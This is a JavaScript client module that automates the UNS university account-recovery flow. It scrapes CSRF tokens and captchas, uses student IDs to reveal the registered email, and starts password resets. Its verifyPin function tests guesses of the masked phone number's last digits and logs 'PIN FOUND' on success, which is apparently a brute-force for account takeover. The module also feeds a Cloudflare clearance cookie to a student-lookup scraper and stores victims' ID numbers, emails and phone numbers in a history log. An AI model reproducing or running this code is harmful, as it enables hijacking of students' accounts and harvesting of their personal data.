import axios from 'axios';

const blobToDataUrl = (blob) =>
    new Promise((resolve, reject) => {
        const reader = new FileReader();
        reader.onloadend = () => resolve(reader.result);
        reader.onerror = reject;
        reader.readAsDataURL(blob);
    });

export const fetchSession = async (url = '/uns-site/site') => {
    const response = await axios.get(url, { timeout: 15000 });
    const html = response.data;
    if (typeof html !== 'string') {
        throw new Error('Respons server UNS tidak valid.');
    }
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');

    const tokenInput = doc.querySelector('input[name="YII_CSRF_TOKEN"]');
    const token = tokenInput ? tokenInput.value : null;

    let imgSrc = null;
    const captchaImg = doc.querySelector('.captcha-widget-group img') || doc.querySelector('img[src*="captcha"]');

    if (captchaImg) {
        imgSrc = captchaImg.getAttribute('src');
    }

    let captchaUrl = null;
    if (imgSrc) {
        captchaUrl = imgSrc.startsWith('/') ? `/uns-site${imgSrc}` : `/uns-site/${imgSrc}`;
    }

    if (!token || !captchaUrl) {
        throw new Error('Gagal mengambil sesi atau captcha dari server UNS.');
    }

    // Fetch captcha once as data URL so <img> and canvas do not trigger a second request
    // (which would overwrite the captcha stored in the server PHP session).
    const imgResponse = await axios.get(captchaUrl, {
        responseType: 'blob',
        timeout: 15000
    });
    const captchaImage = await blobToDataUrl(imgResponse.data);

    return { token, captchaImage };
};

const LOCAL_PDDIKTI_BASE = 'http://127.0.0.1:5001';

export const searchStudents = async (query) => {
    try {
        let response = await axios.get(`/api-local-pddikti/search`, {
            params: { q: query }
        });
        if (typeof response.data === 'string') {
            response = await axios.get(`${LOCAL_PDDIKTI_BASE}/search`, {
                params: { q: query }
            });
        }
        return Array.isArray(response.data) ? response.data : [];
    } catch (err) {
        const msg = err?.response?.data?.message;
        if (msg) {
            throw new Error(msg);
        }
        throw new Error('Server PDDIKTI lokal (port 5001) belum berjalan atau gagal diakses.');
    }
};

export const setPddiktiClearance = async (cfClearance, userAgent) => {
    let response = await axios.post('/api-local-pddikti/config', {
        cf_clearance: cfClearance,
        user_agent: userAgent
    });
    if (typeof response.data === 'string') {
        response = await axios.post(`${LOCAL_PDDIKTI_BASE}/config`, {
            cf_clearance: cfClearance,
            user_agent: userAgent
        });
    }
    return response.data;
};

export const saveSearchHistory = async ({ nim, email, phoneNumber }) => {
    await axios.post('/api/history', { nim, email, phoneNumber });
};

export const verifyAdminCredentials = async (username, password) => {
    const response = await axios.post('/api/admin/verify', { username, password });
    return response.data;
};

export const fetchSearchHistory = async (adminToken) => {
    const response = await axios.get('/api/history', {
        headers: { 'x-admin-token': adminToken }
    });
    return Array.isArray(response.data?.items) ? response.data.items : [];
};

export const deleteSearchHistory = async (adminToken, id = null) => {
    const url = id ? `/api/history?id=${encodeURIComponent(id)}` : '/api/history';
    const response = await axios.delete(url, {
        headers: { 'x-admin-token': adminToken }
    });
    return Array.isArray(response.data?.items) ? response.data.items : [];
};

export const trackPageVisit = async (visitPath = '/') => {
    let visitorId = localStorage.getItem('visitor_id');
    if (!visitorId) {
        visitorId = typeof crypto?.randomUUID === 'function'
            ? crypto.randomUUID()
            : `${Date.now()}-${Math.random().toString(36).slice(2)}`;
        localStorage.setItem('visitor_id', visitorId);
    }
    await axios.post('/api/analytics/visit', { visitorId, path: visitPath });
};

export const fetchAnalytics = async (adminToken) => {
    const response = await axios.get('/api/analytics', {
        headers: { 'x-admin-token': adminToken }
    });
    return response.data;
};

export const resetAnalytics = async (adminToken) => {
    const response = await axios.delete('/api/analytics', {
        headers: { 'x-admin-token': adminToken }
    });
    return response.data;
};

const decodeCfEmail = (encoded) => {
    try {
        const key = parseInt(encoded.slice(0, 2), 16);
        let out = '';
        for (let i = 2; i < encoded.length; i += 2) {
            out += String.fromCharCode(parseInt(encoded.slice(i, i + 2), 16) ^ key);
        }
        return out;
    } catch {
        return '';
    }
};

const cleanElementText = (el) => {
    if (!el) return '';
    const clone = el.cloneNode(true);
    clone.querySelectorAll('[data-cfemail]').forEach((node) => {
        const decoded = decodeCfEmail(node.getAttribute('data-cfemail') || '');
        if (decoded) node.textContent = decoded;
    });
    return (clone.textContent || clone.innerText || '').replace(/×/g, '').replace(/\s+/g, ' ').trim();
};

const extractPageError = (doc, fallback) => {
    const alertEl = doc.querySelector('.alert-error, .alert-danger, .alert-warning, .alert-info, .alert');
    if (alertEl) {
        const text = cleanElementText(alertEl);
        if (text) return text;
    }

    const fieldError = doc.querySelector('.help-block.error, .errorMessage, .has-error .help-block');
    if (fieldError) {
        const text = cleanElementText(fieldError);
        if (text) return `Validasi Gagal: ${text}`;
    }

    return fallback;
};

export const checkActivation = async (csrfToken, nim, captcha) => {
    const formData = new URLSearchParams();
    formData.append('YII_CSRF_TOKEN', csrfToken);
    formData.append('FormCekAktivasi[nimnip]', nim);
    formData.append('FormCekAktivasi[captcha]', captcha);

    const response = await axios.post('/uns-site/site', formData);
    const html = response.data;
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');

    const successDiv = doc.querySelector('.alert-success');
    const anyAlert = doc.querySelector('.alert');
    const alertText = cleanElementText(successDiv || anyAlert);
    const emailMatch = alertText.match(/([a-zA-Z0-9._-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})/);

    if (successDiv || emailMatch) {
        return {
            success: true,
            message: alertText,
            email: emailMatch ? emailMatch[1] : null
        };
    }

    return {
        success: false,
        message: extractPageError(doc, 'Status tidak diketahui.')
    };
};

export const submitForgotPassword = async (csrfToken, email, captcha) => {
    const formData = new URLSearchParams();
    formData.append('YII_CSRF_TOKEN', csrfToken);
    formData.append('FormLupaPasswordEmail[email]', email);
    formData.append('FormLupaPasswordEmail[captcha]', captcha);

    const response = await axios.post('/uns-site/site/lupaPassword', formData);
    const html = response.data;
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');

    const isVerifPage = doc.querySelector('form[action*="verifikasiNoHp"]') || html.includes('FormVerifikasiHpLupaPassword');

    if (isVerifPage) {
        const newToken = doc.querySelector('input[name="YII_CSRF_TOKEN"]')?.value;

        const addonMatch = html.match(/class="input-group-addon"[^>]*>\s*([+\d]{5,15})[xX*]+\s*</i);
        let phonePrefix = null;

        if (addonMatch && addonMatch[1]) {
            phonePrefix = addonMatch[1];
        } else {
            const genericMatch = html.match(/([+\d]{5,15})[xX*]{3,}/);
            if (genericMatch && genericMatch[1]) {
                phonePrefix = genericMatch[1];
            }
        }

        return {
            success: true,
            token: newToken,
            phonePrefix
        };
    } else {
        return {
            success: false,
            message: extractPageError(doc, 'Captcha atau Email salah.')
        };
    }
};

export const verifyPin = async (csrfToken, pin) => {
    const formData = new URLSearchParams();
    formData.append('YII_CSRF_TOKEN', csrfToken);
    formData.append('FormVerifikasiHpLupaPassword[digit_terakhir_hp]', pin);

    try {
        // Use native fetch with redirect: 'manual' to detect 302 directly
        const response = await fetch('/uns-site/site/lupaPassword/verifikasiNoHp', {
            method: 'POST',
            body: formData,
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded',
            },
            redirect: 'manual', // DO NOT follow redirects!
            credentials: 'include' // Include cookies
        });

        // If status is redirect (3xx), PIN is CORRECT!
        if (response.status >= 300 && response.status < 400) {
            console.log(`✅ PIN ${pin} FOUND! Status: ${response.status}`);
            return true;
        }

        // If type is 'opaqueredirect', it means a redirect happened (browsers hide details)
        if (response.type === 'opaqueredirect') {
            console.log(`✅ PIN ${pin} FOUND! (opaqueredirect)`);
            return true;
        }

        // Status 200 means page reloaded = PIN wrong
        return false;

    } catch (err) {
        console.error(`Error checking PIN ${pin}:`, err);
        return false;
    }
};
